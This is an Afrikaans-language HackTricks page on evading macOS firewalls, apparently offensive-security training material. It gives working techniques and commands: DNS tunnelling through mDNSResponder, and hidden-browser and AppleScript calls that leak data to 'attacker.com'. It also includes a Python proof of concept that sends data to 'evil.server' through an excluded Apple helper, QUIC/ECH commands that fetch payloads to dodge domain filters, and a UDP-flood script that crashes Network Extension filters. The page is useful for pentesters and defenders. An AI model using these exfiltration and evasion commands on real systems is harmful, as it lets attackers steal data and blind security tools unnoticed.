# <span class="translation-source-anchor" id="macos-bypassing-firewalls"></span>macOS-omseiling van firewalls

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="found-techniques"></span>Tegnieke wat werk

Die volgende tegnieke is gevind om in sommige macOS-firewalltoepassings te werk.

### <span class="translation-source-anchor" id="abusing-whitelist-names"></span>Misbruik van witlysname

- Byvoorbeeld, deur die wanware name van bekende macOS-prosesse te gee, soos **`launchd`**

### <span class="translation-source-anchor" id="synthetic-click"></span>Gesimuleerde klik

- As die firewall die gebruiker om toestemming vra, laat die wanware **op toelaat klik**

### <span class="translation-source-anchor" id="use-apple-signed-binaries"></span>**Gebruik Apple-ondertekende binaries**

- Soos **`curl`**, maar ook ander, soos **`whois`**

### <span class="translation-source-anchor" id="well-known-apple-domains"></span>Bekende Apple-domeine

Die firewall laat moontlik verbindings na bekende Apple-domeine toe, soos **`apple.com`** of **`icloud.com`**. En iCloud kan as ’n C2 gebruik word.

### <span class="translation-source-anchor" id="generic-bypass"></span>Algemene omseiling

Enkele idees om firewalls te probeer omseil

### <span class="translation-source-anchor" id="check-allowed-traffic"></span>Gaan toegelate verkeer na

As jy weet watter verkeer toegelaat word, kan jy moontlik domeine identifiseer wat op ’n witlys is, of bepaal watter toepassings toegang daartoe het.

```bash
lsof -i TCP -sTCP:ESTABLISHED
```

### <span class="translation-source-anchor" id="abusing-dns"></span>Misbruik van DNS

Op macOS kommunikeer ’n proses **nie** self met die DNS-bediener nie. Naamomskakeling word via **XPC** deur **`mDNSResponder`** (`/usr/sbin/mDNSResponder`), ’n Apple-ondertekende stelseldemon, bemiddel. Elke navraag op die masjien verlaat dus die gasheer as verkeer **vanaf `mDNSResponder`** , eerder as vanaf die proses wat die navraag wou doen. Firewalls vertrou daardie demon dus gewoonlik onvoorwaardelik — om dit te blokkeer, sal naamomskakeling vir die hele stelsel laat ophou werk.<sup>[[1]](#references)</sup>

Dit maak DNS ’n kanaal wat oop bly, selfs wanneer die firewall die wanware se eie sokkies blokkeer:<sup>[[1]](#references)</sup>

1. Die wanware probeer aan `evil.com` koppel. Die firewall ondersoek die wanware se **eie** uitgaande verbinding en **blokkeer** dit.
2. Die wanware vra eerder vir `mDNSResponder` om `evil.com` via XPC te **omskakel** .
3. Die firewall ondersoek die gevolglike navraag, sien dat die vertroude, Apple-ondertekende naamomskakelaar die oorsprong is, en **laat dit toe**.
4. Die navraag bereik die DNS-bediener — en as die aanvaller die gesaghebbende bediener vir `evil.com` bestuur, beheer hulle albei kante van die kommunikasie.

Omdat die aanvaller daardie sone besit, is geen “verbinding” ooit nodig nie: data word binne die **navraagetikette** weggesmokkel (bv. `<encoded-chunk>.evil.com`) en opdragte kom terug binne die **antwoordrekords** (TXT, A, CNAME…), wat klassieke DNS-tonneling is wat deur ’n proses ry wat ten volle op die witlys is.

Enige proses sonder spesiale voorregte kan die daemon direk beheer; dit is ’n maklike manier om te bevestig dat die pad oop is:

```bash
# resolution is performed by mDNSResponder on the caller's behalf
dns-sd -G v4v6 evil.com
```

### <span class="translation-source-anchor" id="via-browser-apps"></span>Via blaaiertoepassings

- **oascript**

```applescript
tell application "Safari"
    run
    tell application "Finder" to set visible of process "Safari" to false
    make new document
    set the URL of document 1 to "https://attacker.com?data=data%20to%20exfil
end tell
```

- Google Chrome

```bash
"Google Chrome" --crash-dumps-dir=/tmp --headless "https://attacker.com?data=data%20to%20exfil"
```

- Firefox

```bash
firefox-bin --headless "https://attacker.com?data=data%20to%20exfil"
```

- Safari

```bash
open -j -a Safari "https://attacker.com?data=data%20to%20exfil"
```

### <span class="translation-source-anchor" id="via-processes-injections"></span>Via prosesinspuitings

As jy **kode in ’n proses kan inspuit** wat toegelaat word om aan enige bediener te koppel, kan jy die firewallbeskerming omseil:


{{#ref}}
macos-proces-abuse/
{{#endref}}

---

## <span class="translation-source-anchor" id="recent-macos-firewall-bypass-vulnerabilities-2023-2025"></span>Onlangse kwesbaarhede waarmee macOS-firewalls omseil kan word (2023–2025)

### <span class="translation-source-anchor" id="web-content-filter-screen-time-bypass--cve-2024-44206"></span>Omseiling van webinhoudfilter (Skermtyd) – **CVE-2024-44206**
In Julie 2024 het Apple ’n kritieke fout in Safari/WebKit reggestel wat die stelselwye “Webinhoudfilter” wat deur Skermtyd se ouerbeheer gebruik word, gebreek het.
’n Spesiaal saamgestelde URI (byvoorbeeld met dubbel URL-geënkodeerde “://”) word nie deur die Skermtyd-ACL herken nie, maar word deur WebKit aanvaar, sodat die versoek ongefilterd uitgestuur word. Enige proses wat ’n URL kan oopmaak (insluitend sandbox- of ongetekende kode) kan dus domeine bereik wat uitdruklik deur die gebruiker of ’n MDM-profiel geblokkeer is.<sup>[[2]](#references)</sup>

Praktiese toets (ongepatchte stelsel):

```bash
open "http://attacker%2Ecom%2F./"   # should be blocked by Screen Time
# if the patch is missing Safari will happily load the page
```

### <span class="translation-source-anchor" id="packet-filter-pf-rule-ordering-bug-in-early-macos-14-sonoma"></span>Fout met reëlvolgorde in Packet Filter (PF) in vroeë macOS 14 “Sonoma”
Tydens die macOS 14-beta-siklus het Apple ’n regressie ingevoer in die gebruikersruimte-omhulsel rondom **`pfctl`**.
Reëls wat met die sleutelwoord `quick` bygevoeg is (wat deur baie VPN-doodskakelaars gebruik word), is stilweg geïgnoreer, wat verkeerslekkasies veroorsaak het selfs wanneer ’n VPN-/firewall-koppelvlak aangedui het dat verkeer *geblokkeer* is. Die fout is deur verskeie VPN-verskaffers bevestig en in RC 2 (bou 23A344) reggestel.<sup>[[6]](#references)</sup>

Vinnige lektoets:

```bash
pfctl -sr | grep quick       # rules are present…
sudo tcpdump -n -i en0 not port 53   # …but packets still leave the interface
```

### <span class="translation-source-anchor" id="abusing-apple-signed-helper-services-legacy--pre-macos-112"></span>Misbruik van Apple-ondertekende helperdienste (verouderd – voor macOS 11.2)
Voor macOS 11.2 het die **`ContentFilterExclusionList`** ongeveer 50 Apple-binêre lêers, soos **`nsurlsessiond`** en die App Store, toegelaat om alle sokfilter-firewalls wat met die Network Extension-raamwerk geïmplementeer is, te omseil (LuLu, Little Snitch, ens.).
Wanware kon eenvoudig ’n uitgeslote proses begin—of kode daarin inspuit—en sy eie verkeer deur die reeds toegelate sok tonnel. Apple het die uitsluitingslys in macOS 11.2 heeltemal verwyder, maar die tegniek is steeds relevant op stelsels wat nie opgegradeer kan word nie.<sup>[[3]](#references)</sup>

Voorbeeld van ’n bewys-van-konsep (voor 11.2):

```python
import subprocess, socket
# Launch excluded App Store helper (path collapsed for clarity)
subprocess.Popen(['/System/Applications/App\\ Store.app/Contents/MacOS/App Store'])
# Connect through the inherited socket
s = socket.create_connection(("evil.server", 443))
s.send(b"exfil...")
```

### <span class="translation-source-anchor" id="quicech-to-evade-network-extension-domain-filters-macos-12"></span>QUIC/ECH om Network Extension-domeinfilters te ontduik (macOS 12+)
NEFilter-pakket-/dataverskaffers maak staat op die TLS ClientHello se SNI/ALPN. Met **HTTP/3 oor QUIC (UDP/443)** en **Encrypted Client Hello (ECH)** bly die SNI geënkripteer, kan NetExt nie die vloei ontleed nie, en misluk gasheernaamreëls dikwels op ’n veilige manier, wat wanware toelaat om geblokkeerde domeine te bereik sonder om DNS te gebruik.<sup>[[5]](#references)</sup>

Minimale PoC:

```bash
# Chrome/Edge – force HTTP/3 and ECH
/Applications/Google\ Chrome.app/Contents/MacOS/Google\ Chrome \
  --enable-quic --origin-to-force-quic-on=attacker.com:443 \
  --enable-features=EncryptedClientHello --user-data-dir=/tmp/h3test \
  https://attacker.com/payload

# cURL 8.10+ built with quiche
curl --http3-only https://attacker.com/payload
```

As QUIC/ECH steeds geaktiveer is, is dit ’n maklike manier om gasheernaamfilters te ontduik.

### <span class="translation-source-anchor" id="macos-15-sequoia-network-extension-instability-20242025"></span>Onstabiliteit van macOS 15 “Sequoia” Network Extension (2024–2025)
Vroeë 15.0/15.1-weergawes laat derdeparty-**Network Extension** -filters (LuLu, Little Snitch, Defender, SentinelOne, ens.) ineenstort. Wanneer die filter herbegin, laat vaar macOS sy vloeireëls en skakel baie produkte oor na ’n oop beleid. As die filter met duisende kort UDP-vloeie oorlaai word (of QUIC/ECH afgedwing word), kan dit herhaaldelik ineenstort en ’n tydvenster vir C2/uitvloeiing skep terwyl die GUI steeds beweer dat die firewall loop.<sup>[[4]](#references)</sup>

Vinnige reproduksie (veilige laboratoriumrekenaar):

```bash
# create many short UDP flows to exhaust NE filter queues
python3 - <<'PY'
import socket, os
for i in range(5000):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.sendto(b'X'*32, ('1.1.1.1', 53))
PY
# watch for NetExt crash / reconnect loop
log stream --predicate 'subsystem == "com.apple.networkextension"' --style syslog
```

---

## <span class="translation-source-anchor" id="tooling-tips-for-modern-macos"></span>Wenke oor gereedskap vir moderne macOS

1. Inspekteer huidige PF-reëls wat GUI-firewalls genereer:
   ```bash
   sudo pfctl -a com.apple/250.ApplicationFirewall -sr
   ```
2. Lys binaries wat reeds die *outgoing-network* -regte het (nuttig om daarop saam te ry):
   ```bash
   codesign -d --entitlements :- /path/to/bin 2>/dev/null \
       | plutil -extract com.apple.security.network.client xml1 -o - -
   ```
3. Registreer programmaties jou eie Network Extension-inhoudfilter in Objective-C/Swift.  
   ’n Minimale rootless-PoC wat pakkette na ’n plaaslike sok stuur, is beskikbaar in Patrick Wardle se **LuLu** -bronkode.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [DEF CON 26 - Patrick Wardle - Fire & Ice: macOS-firewalls bou en breek](https://www.youtube.com/watch?v=UlT5KFTMn2k)
- [2] [Apple-webinhoudfilter-omseiling bied onbeperkte toegang tot geblokkeerde inhoud (CVE-2024-44206) - Nosebeard Labs](https://nosebeard.co/advisories/nbl-001.html)
- [3] [Apple verwyder macOS-funksie wat programme toegelaat het om firewallsekuriteit te omseil - The Hacker News](https://thehackernews.com/2021/01/apple-removes-macos-feature-that.html)
- [4] [Kubersekuriteitsprodukte val uit ná macOS Sequoia-opdatering - SecurityWeek](https://www.securityweek.com/cybersecurity-products-conking-out-after-macos-sequoia-update/)
- [5] [Gebruik netwerkbeskerming om macOS-verbindings met kwaadwillige webwerwe te help voorkom - Microsoft Defender for Endpoint | Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/network-protection-macos)
- [6] [macOS 14 Sonoma-firewallfout reggestel! - Mullvad VPN Blog](https://mullvad.net/en/blog/2023/9/22/macos-14-sonoma-firewall-bug-fixed)

{{#include ../../banners/hacktricks-training.md}}
